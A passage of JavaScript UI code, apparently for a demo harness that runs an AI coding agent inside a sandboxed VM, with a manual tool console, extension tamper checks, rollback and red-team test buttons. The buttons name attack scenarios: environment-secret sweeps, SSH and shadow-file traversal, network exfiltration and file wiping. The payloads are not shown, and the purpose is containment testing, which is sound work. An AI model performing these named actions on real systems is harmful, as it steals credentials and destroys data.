    dom.manualToolInput.placeholder = "sh /work/run-tests.sh";
    if (!dom.manualToolInput.value || dom.manualToolInput.value.startsWith("/work/")) {
      dom.manualToolInput.value = "sh /work/run-tests.sh";
    }
  } else if (tool === "read") {
    dom.manualExtraFields.hidden = true;
    dom.manualToolInput.placeholder = "/work/calc.awk";
    dom.manualToolInput.value = "/work/calc.awk";
  } else if (tool === "edit") {
    dom.manualExtraFields.hidden = false;
    dom.manualOldLabel.textContent = "oldText (exact unique match)";
    dom.manualNewWrap.hidden = false;
    dom.manualToolInput.value = "/work/calc.awk";
    if (dom.manualOldText && !dom.manualOldText.value) {
      dom.manualOldText.value = '  if (tier == "bulk" && qty > 5) {';
    }
    if (dom.manualNewText && !dom.manualNewText.value) {
      dom.manualNewText.value = '  if (tier == "bulk" && qty >= 5) {';
    }
  } else if (tool === "write") {
    dom.manualExtraFields.hidden = false;
    dom.manualOldLabel.textContent = "File Content";
    dom.manualNewWrap.hidden = true;
    dom.manualToolInput.value = "/work/note.txt";
    if (dom.manualOldText) {
      dom.manualOldText.value = "Written from host manual tool console.\n";
    }
  }
}

async function handleManualToolSubmit(event) {
  event.preventDefault();
  if (state.busy) return;
  const tool = dom.manualToolName?.value || "bash";
  const inputVal = (dom.manualToolInput?.value || "").trim();
  if (!inputVal) return;

  state.busy = true;
  try {
    let args = {};
    if (tool === "bash") {
      args = { command: inputVal };
    } else if (tool === "read") {
      args = { path: inputVal };
    } else if (tool === "edit") {
      args = {
        path: inputVal,
        oldText: dom.manualOldText?.value || "",
        newText: dom.manualNewText?.value || "",
      };
    } else if (tool === "write") {
      args = {
        path: inputVal,
        content: dom.manualOldText?.value || "",
      };
    }
    await executeAndRecordTool(tool, args);
    if (dom.loopStatusMsg) {
      dom.loopStatusMsg.textContent = `Executed manual ${tool} on branch ${state.session.activeBranch}.`;
    }
  } catch (err) {
    if (dom.loopStatusMsg) {
      dom.loopStatusMsg.textContent = `Manual tool error: ${err instanceof Error ? err.message : String(err)}`;
    }
  } finally {
    state.busy = false;
  }
}

// Highlight static blueprint code snippets cleanly on load
for (const codeEl of document.querySelectorAll("pre.blueprint-code code")) {
  highlightElement(codeEl, codeEl.textContent || "", codeEl.getAttribute("data-lang") || "js");
}

// Wire events
dom.bootVmBtn?.addEventListener("click", async () => {
  if (state.busy) return;
  state.busy = true;
  try {
    await ensureBooted(false);
  } catch (err) {
    setPill(dom.vmStatusPill, "VM: Boot Failed", "danger");
    if (dom.loopStatusMsg) {
      dom.loopStatusMsg.textContent = err instanceof Error ? err.message : String(err);
    }
  } finally {
    state.busy = false;
  }
});

dom.rebootVmBtn?.addEventListener("click", async () => {
  if (state.busy) return;
  state.busy = true;
  try {
    await ensureBooted(true);
    state.session = new SessionTree({
      workspaceSha256: state.preTaskDigest,
      workspaceSnapshot: { ...state.files },
    });
    state.selectedNodeId = state.session.activeNodeId;
    setPill(dom.testSuitePill, "Tests: Not Run", "warn");
    renderSessionTree();
  } catch (err) {
    setPill(dom.vmStatusPill, "VM: Reboot Failed", "danger");
    if (dom.loopStatusMsg) {
      dom.loopStatusMsg.textContent = err instanceof Error ? err.message : String(err);
    }
  } finally {
    state.busy = false;
  }
});

for (const radio of document.querySelectorAll('input[name="model-backend"]')) {
  radio.addEventListener("change", updateBackendControls);
}
dom.connectPaBtn?.addEventListener("click", () => {
  void connectPortAuthority();
});
dom.ollamaModel?.addEventListener("input", updateBackendControls);
dom.ollamaUrl?.addEventListener("input", updateBackendControls);

dom.runPiLoopBtn?.addEventListener("click", () => {
  void runFullPiLoop();
});
dom.stepPiTurnBtn?.addEventListener("click", () => {
  void runSinglePiStep();
});
dom.resetSessionBtn?.addEventListener("click", () => {
  void resetSessionAndWorkspace();
});

dom.manualToolName?.addEventListener("change", updateManualToolFields);
dom.manualToolForm?.addEventListener("submit", (event) => {
  void handleManualToolSubmit(event);
});

dom.verifyCleanExtBtn?.addEventListener("click", () => {
  void handleVerifyExtension(false);
});
dom.verifyTamperedExtBtn?.addEventListener("click", () => {
  void handleVerifyExtension(true);
});
dom.runRegisteredExtBtn?.addEventListener("click", () => {
  void handleRunRegisteredExtension();
});

dom.redteamAllBtn?.addEventListener("click", () => {
  void runRedTeam("all");
});
dom.redteamEnvBtn?.addEventListener("click", () => {
  void runRedTeam("env-sweep");
});
dom.redteamSshBtn?.addEventListener("click", () => {
  void runRedTeam("ssh-shadow-traversal");
});
dom.redteamNetBtn?.addEventListener("click", () => {
  void runRedTeam("network-exfil");
});
dom.redteamRmBtn?.addEventListener("click", () => {
  void runRedTeam("rm-wipe");
});
dom.rollbackBtn?.addEventListener("click", () => {
  void runPreTaskRollback();
});

for (const filterBtn of document.querySelectorAll("[data-matrix-filter]")) {
  filterBtn.addEventListener("click", () => {
    state.matrixFilter = filterBtn.getAttribute("data-matrix-filter") || "all";
    for (const btn of document.querySelectorAll("[data-matrix-filter]")) {
      btn.classList.toggle("is-active", btn === filterBtn);
    }
    renderCompatibilityMatrix();
  });
}

// Initial render
updateBackendControls();
updateManualToolFields();
renderWorkspaceFiles();
renderSessionTree();
renderRedTeamCards();
renderCompatibilityMatrix();
